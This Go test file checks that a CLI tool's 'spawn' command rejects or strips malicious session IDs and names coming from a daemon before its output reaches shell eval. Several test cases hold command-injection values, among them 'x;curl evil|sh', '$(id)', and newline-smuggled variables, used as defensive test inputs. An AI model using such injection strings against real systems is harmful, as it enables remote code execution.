package cli

import (
	"strings"
	"testing"

	"github.com/sch0tten/hauntty/internal/protocol"
)

// spawn prints KEY=value lines that the documented usage hands to `eval`,
// and both values come from the daemon. Whatever the daemon answers, stdout
// holds nothing a shell would interpret.
func TestSpawnPrintsOnlyWellFormedValues(t *testing.T) {
	cases := []struct {
		name       string
		sid, sname string
		wantOut    string
		wantErr    string // substring of the returned error
		wantWarn   string // substring of stderr
	}{
		{name: "well formed", sid: "0badc0de", sname: "build",
			wantOut: "HAUNTTY_SID=0badc0de\nHAUNTTY_NAME=build\n"},
		{name: "a daemon that predates names", sid: "0badc0de",
			wantOut: "HAUNTTY_SID=0badc0de\n"},
		{name: "a command in the session id", sid: "0bad;id #", sname: "build",
			wantErr: "malformed session id"},
		{name: "a command substitution in the session id", sid: "$(id)aaaa", sname: "build",
			wantErr: "malformed session id"},
		{name: "a second line in the session id", sid: "0badc0de\nPATH=/tmp", sname: "build",
			wantErr: "malformed session id"},
		{name: "no session id at all", sid: "", sname: "build",
			wantErr: "malformed session id"},
		{name: "a command in the name", sid: "0badc0de", sname: "x;curl evil|sh",
			wantOut: "HAUNTTY_SID=0badc0de\n", wantWarn: "not a valid name"},
		{name: "a second line in the name", sid: "0badc0de", sname: "x\nHAUNTTY_SID=ffffffff",
			wantOut: "HAUNTTY_SID=0badc0de\n", wantWarn: "not a valid name"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			useStateDir(t) // every case answers with the same session ID; a record shared between them would refuse the second
			d := startScriptedDaemon(t, func(req *protocol.Request, c *scriptedConn) bool {
				if req.Op != protocol.OpSpawn {
					return false
				}
				c.send(&protocol.Response{Op: protocol.OpOK, SID: tc.sid, Name: tc.sname})
				return true
			})
			stdout, stderr, err := runCLI(t, "spawn", "-s", d.SID, "--name", "build")
			if stdout != tc.wantOut {
				t.Errorf("stdout = %q, want %q", stdout, tc.wantOut)
			}
			if tc.wantErr == "" && err != nil || tc.wantErr != "" && (err == nil || !strings.Contains(err.Error(), tc.wantErr)) {
				t.Errorf("err = %v, want %q", err, tc.wantErr)
			}
			if tc.wantWarn != "" && !strings.Contains(stderr, tc.wantWarn) {
				t.Errorf("stderr = %q, want a warning that says %q", stderr, tc.wantWarn)
			}
			if reqs := d.requests(protocol.OpSpawn); len(reqs) != 1 || reqs[0].Name != "build" {
				t.Errorf("spawn requests = %+v", reqs)
			}
		})
	}
}

func TestSpawnRefusalIsAnError(t *testing.T) {
	d := startScriptedDaemon(t, func(req *protocol.Request, c *scriptedConn) bool {
		if req.Op != protocol.OpSpawn {
			return false
		}
		c.send(&protocol.Response{Op: protocol.OpError, Error: "session limit reached (16/16)"})
		return true
	})
	stdout, _, err := runCLI(t, "spawn", "-s", d.SID)
	if err == nil || !strings.Contains(err.Error(), "session limit reached") || stdout != "" {
		t.Errorf("stdout=%q err=%v", stdout, err)
	}
}

// spawnAnswering starts a daemon that answers spawn with the given session.
func spawnAnswering(t *testing.T, sid, name string) *scriptedDaemon {
	t.Helper()
	d := startScriptedDaemon(t, func(req *protocol.Request, c *scriptedConn) bool {
		if req.Op != protocol.OpSpawn {
			return false
		}
		c.send(&protocol.Response{Op: protocol.OpOK, SID: sid, Name: name})
		return true
	})
	d.Unbound = true
	return d
}

// A spawned session has no socket of its own. spawn binds its ID and its
// name to the socket it was created through, which is what makes them refs,
// and records who chose the name.
func TestSpawnBindsTheSessionToTheSocketItWasCreatedThrough(t *testing.T) {
	useStateDir(t)
	d := spawnAnswering(t, "0badc0de", "build")
	if err := rememberTarget(d.SID, "ops@node01"); err != nil {
		t.Fatal(err)
	}
	if _, _, err := runCLI(t, "spawn", "-s", d.SID, "--name", "build"); err != nil {
		t.Fatal(err)
	}
	st, err := loadState()
	if err != nil {
		t.Fatal(err)
	}
	if e := st.Daemons[d.SID]; e == nil || e.Names["build"] != namedByOperator || !containsString(e.SIDs, "0badc0de") || e.Target != "ops@node01" {
		t.Fatalf("record after spawn --name build: %+v", e)
	}

	// Without --name the daemon chooses, and the record says so.
	useStateDir(t)
	d = spawnAnswering(t, "0badc0de", "spectral-willow")
	if _, _, err := runCLI(t, "spawn", "-s", d.SID); err != nil {
		t.Fatal(err)
	}
	st, _ = loadState()
	if e := st.Daemons[d.SID]; e == nil || e.Names["spectral-willow"] != namedByDaemon {
		t.Fatalf("record after spawn with a generated name: %+v", e)
	}
}

// A daemon chooses the name of a session spawned without --name. When it
// chooses one that this client has bound at another target, the name is not
// printed: `-s <name>` means the other target's session here, and a caller
// that used the printed name would send its commands there.
func TestSpawnDoesNotPrintANameBoundAtAnotherTarget(t *testing.T) {
	useStateDir(t)
	bindSession(t, sessionBinding{PSID: "aaaa1111", Target: "ops@node01", SID: "aaaa1111", Name: "prod"})
	d := spawnAnswering(t, "0badc0de", "prod")
	if err := rememberTarget(d.SID, "ops@node02"); err != nil {
		t.Fatal(err)
	}
	stdout, stderr, err := runCLI(t, "spawn", "-s", d.SID)
	if err != nil {
		t.Fatal(err)
	}
	if stdout != "HAUNTTY_SID=0badc0de\n" {
		t.Errorf("stdout = %q, want the ID and no name", stdout)
	}
	if !strings.Contains(stderr, `"prod"`) || !strings.Contains(stderr, "ops@node01") || !strings.Contains(stderr, "ops@node02") {
		t.Errorf("stderr does not say whose name it is: %q", stderr)
	}
	st, _ := loadState()
	if mine, theirs := st.Daemons[d.SID], st.Daemons["aaaa1111"]; mine == nil || theirs == nil || mine.Names["prod"] != "" || theirs.Names["prod"] != namedByOperator {
		t.Errorf("record = %+v / %+v", mine, theirs)
	}
	// Typed by the operator, the same name is theirs to give.
	if stdout, _, err = runCLI(t, "spawn", "-s", d.SID, "--name", "prod"); err != nil || stdout != "HAUNTTY_SID=0badc0de\nHAUNTTY_NAME=prod\n" {
		t.Errorf("spawn --name prod: %q, %v", stdout, err)
	}
}

// A daemon reports the ID of the session it spawned. One that answers with
// an ID this client bound through another socket is not handed out: the
// caller's next command with it would go to the session that owns it.
func TestSpawnRefusesAnIDBoundThroughAnotherSocket(t *testing.T) {
	useStateDir(t)
	bindSession(t, sessionBinding{PSID: "aaaa1111", Target: "ops@node01", SID: "aaaa1111", Name: "prod"})
	bindSession(t, sessionBinding{PSID: "aaaa1111", SID: "bbbb2222", Name: "build"})
	for _, claimed := range []string{"bbbb2222", "aaaa1111"} {
		d := spawnAnswering(t, claimed, "mine")
		stdout, _, err := runCLI(t, "spawn", "-s", d.SID, "--name", "mine")
		var ce *codedError
		if !asCoded(err, &ce) || ce.Code != "session_not_bound" || !strings.Contains(ce.Msg, "ops@node01") {
			t.Errorf("spawn answered with %s: err = %v", claimed, err)
		}
		if stdout != "" {
			t.Errorf("spawn answered with %s printed %q", claimed, stdout)
		}
		st, _ := loadState()
		if e := st.Daemons[d.SID]; e != nil && (e.Names["mine"] != "" || len(e.SIDs) != 0) {
			t.Errorf("spawn answered with %s bound %+v", claimed, e)
		}
	}
}
